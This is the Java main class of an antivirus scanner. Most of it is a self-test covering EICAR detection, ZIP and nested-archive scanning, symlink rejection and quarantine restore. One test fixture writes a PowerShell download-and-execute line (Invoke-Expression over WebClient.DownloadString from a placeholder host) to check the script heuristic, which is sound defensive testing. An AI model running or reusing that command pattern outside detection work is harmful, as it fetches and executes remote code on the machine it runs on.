package ai.duckos.beelzebub;

import java.io.IOException;

import java.nio.file.*;
import java.security.MessageDigest;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;
import java.util.*;
import java.util.concurrent.atomic.AtomicBoolean;

public final class Main {
    private Main() {}
    public static void main(String[] args) throws Exception {
        if (args.length > 0 && args[0].equals("advanced")) {
            int status = dev.ivanvhs.beelzebub.BavAdvanced.run(Arrays.copyOfRange(args, 1, args.length));
            if (status != 0) System.exit(status);
            return;
        }
        if (args.length > 0 && args[0].equals("--self-test")) { selfTest(); return; }
        if (args.length > 1 && args[0].equals("--scan")) {
            ScanResult result = new ScannerEngine(new SignatureCatalog()).scan(Path.of(args[1]), new AtomicBoolean(), null);
            System.out.println(json(result));
            if (!result.coverageComplete()) System.exit(2);
            if (result.threatsFound() > 0) System.exit(1);
            return;
        }
        BeelzebubAV.open();
    }
    private static String escape(String value) {
        StringBuilder out = new StringBuilder(value.length() + 16);
        for (int index = 0; index < value.length(); index++) {
            char ch = value.charAt(index);
            switch (ch) {
                case '\\' -> out.append("\\\\");
                case '"' -> out.append("\\\"");
                case '\b' -> out.append("\\b");
                case '\f' -> out.append("\\f");
                case '\n' -> out.append("\\n");
                case '\r' -> out.append("\\r");
                case '\t' -> out.append("\\t");
                default -> {
                    if (ch < 0x20) out.append(String.format(Locale.ROOT, "\\u%04x", (int) ch));
                    else out.append(ch);
                }
            }
        }
        return out.toString();
    }
    private static String json(ScanResult r) {
        StringBuilder out = new StringBuilder("{\"schema\":\"beelzebub.scan-report.v1\",\"target\":\"")
                .append(escape(r.target().toString())).append("\",\"files_scanned\":").append(r.filesScanned())
                .append(",\"bytes_scanned\":").append(r.bytesScanned()).append(",\"skipped\":").append(r.skipped())
                .append(",\"failures\":").append(r.failures()).append(",\"cancelled\":").append(r.cancelled())
                .append(",\"timed_out\":").append(r.timedOut())
                .append(",\"budget_exceeded\":").append(r.budgetExceeded())
                .append(",\"coverage_complete\":").append(r.coverageComplete())
                .append(",\"duration_ms\":").append(r.duration().toMillis()).append(",\"findings\":[");
        for (int i=0;i<r.findings().size();i++) {
            var f=r.findings().get(i); if(i>0) out.append(',');
            out.append("{\"path\":\"").append(escape(f.path().toString())).append("\",\"sha256\":\"").append(f.sha256())
                    .append("\",\"name\":\"").append(escape(f.name())).append("\",\"severity\":\"").append(f.severity())
                    .append("\",\"reason\":\"").append(escape(f.reason())).append("\",\"size\":").append(f.size()).append('}');
        }
        return out.append("]}").toString();
    }
    private static void selfTest() throws Exception {
        Path temp = Files.createTempDirectory("beelzebub-self-test-");
        String previousData = System.getProperty("duckos.beelzebub.data");
        System.setProperty("duckos.beelzebub.data", temp.resolve("data").toString());
        try {
            String eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
            Path test = temp.resolve("eicar.com"); Files.writeString(test, "x".repeat(65536) + eicar);
            ScannerEngine engine = new ScannerEngine(new SignatureCatalog());
            var finding = engine.scanFile(test);
            if (finding == null || !finding.name().equals("EICAR test file")) throw new AssertionError("EICAR detector failed");

            Path archive = temp.resolve("eicar.zip");
            try (ZipOutputStream zip = new ZipOutputStream(Files.newOutputStream(archive))) {
                zip.putNextEntry(new ZipEntry("payload/eicar.com"));
                zip.write("x".repeat(65536).getBytes(java.nio.charset.StandardCharsets.US_ASCII));
                zip.write(eicar.getBytes(java.nio.charset.StandardCharsets.US_ASCII));
                zip.closeEntry();
            }
            var archiveFinding = engine.scanFile(archive);
            if (archiveFinding == null || !archiveFinding.reason().contains("payload/eicar.com"))
                throw new AssertionError("ZIP entry inspection failed");

            Path unsupported = temp.resolve("payload.rar");
            Files.write(unsupported, new byte[] {'R', 'a', 'r', '!', 0x1a, 7, 0});
            boolean unsupportedIsIncomplete = false;
            try {
                engine.scanFile(unsupported);
            } catch (java.io.IOException expected) {
                unsupportedIsIncomplete = expected.getMessage().contains("не поддерживается");
            }
            if (!unsupportedIsIncomplete)
                throw new AssertionError("Unsupported archive was not marked incomplete");

            Path archiveRoot = Files.createDirectory(temp.resolve("archive-root"));
            Files.copy(archive, archiveRoot.resolve("eicar.zip"));
            Path nested = archiveRoot.resolve("nested.zip");
            try (ZipOutputStream zip = new ZipOutputStream(Files.newOutputStream(nested))) {
                zip.putNextEntry(new ZipEntry("inner.zip"));
                zip.write(new byte[] {'P', 'K', 3, 4, 0, 0, 0, 0});
                zip.closeEntry();
            }
            ScanResult archiveScan = engine.scan(archiveRoot, new AtomicBoolean(false), null);
            if (archiveScan.findings().stream().noneMatch(item -> item.name().equals("EICAR test file")))
                throw new AssertionError("Directory ZIP scanning lost an inner finding");
            if (archiveScan.coverageComplete() || archiveScan.skipped() == 0)
                throw new AssertionError("Nested archive was incorrectly reported as fully scanned");

            Path script = temp.resolve("dropper.ps1");
            Files.writeString(script, "Invoke-Expression (New-Object Net.WebClient).DownloadString('https://invalid.local/x'); [Convert]::FromBase64String('AA==')");
            var heuristic = engine.scanFile(script);
            if (heuristic == null || !heuristic.severity().equals("SUSPICIOUS")) throw new AssertionError("Script heuristic failed");
            Path known = temp.resolve("known.bin"); Files.writeString(known, "known-indicator-payload");
            String hash = HexFormat.of().formatHex(MessageDigest.getInstance("SHA-256").digest(Files.readAllBytes(known)));
            Path feed = temp.resolve("feed.txt"); Files.writeString(feed, hash + "|HIGH|Self-test indicator\n");
            SignatureCatalog imported = new SignatureCatalog(); imported.importFile(feed);
            if (!new ScannerEngine(imported).scanFile(known).name().equals("Self-test indicator")) throw new AssertionError("Signature import failed");
            try {
                Path link = temp.resolve("link");
                Files.createSymbolicLink(link, test);
                boolean rejected = false;
                try {
                    engine.scanFile(link);
                } catch (IOException expected) {
                    rejected = true;
                }
                if (!rejected) throw new AssertionError("Symlink was not rejected");
            } catch (UnsupportedOperationException | FileSystemException unavailable) {
                // The host filesystem may not permit creating symlinks for an unprivileged test.
            }
            Path original = temp.resolve("restore-me.txt"); Files.writeString(original, "quarantine-test");
            QuarantineService service = new QuarantineService(); var entry = service.quarantine(original);
            if (Files.exists(original)) throw new AssertionError("Quarantine did not move file");
            if (!Files.readString(service.restore(entry.id())).equals("quarantine-test")) throw new AssertionError("Restore failed");
            Path collision = temp.resolve("collision.txt"); Files.writeString(collision, "original");
            var collisionEntry = service.quarantine(collision); Files.writeString(collision, "do-not-overwrite");
            try { service.restore(collisionEntry.id()); throw new AssertionError("Restore overwrote existing file"); }
            catch (java.io.IOException expected) {}

            Path tamper = temp.resolve("tamper.txt"); Files.writeString(tamper, "original-payload");
            var tamperEntry = service.quarantine(tamper);
            Path storedTamper = AppPaths.quarantine().resolve(tamperEntry.id() + ".blob");
            Files.writeString(storedTamper, "modified-payload", StandardOpenOption.WRITE, StandardOpenOption.TRUNCATE_EXISTING);
            try { service.restore(tamperEntry.id()); throw new AssertionError("Restore accepted a modified quarantine object"); }
            catch (java.io.IOException expected) {}
            if (Files.exists(tamper)) throw new AssertionError("Tampered quarantine object was restored");

            System.out.println("Beelzebub AV self-test: PASS (EICAR buffer/ZIP, SHA-256, script heuristics, archive limits, symlink policy, quarantine integrity and restore collision)");
        } finally {
            if (previousData == null) System.clearProperty("duckos.beelzebub.data");
            else System.setProperty("duckos.beelzebub.data", previousData);
            try (var paths = Files.walk(temp)) {
                paths.sorted(Comparator.reverseOrder()).forEach(p -> { try { Files.deleteIfExists(p); } catch (Exception ignored) {} });
            }
        }
    }
}
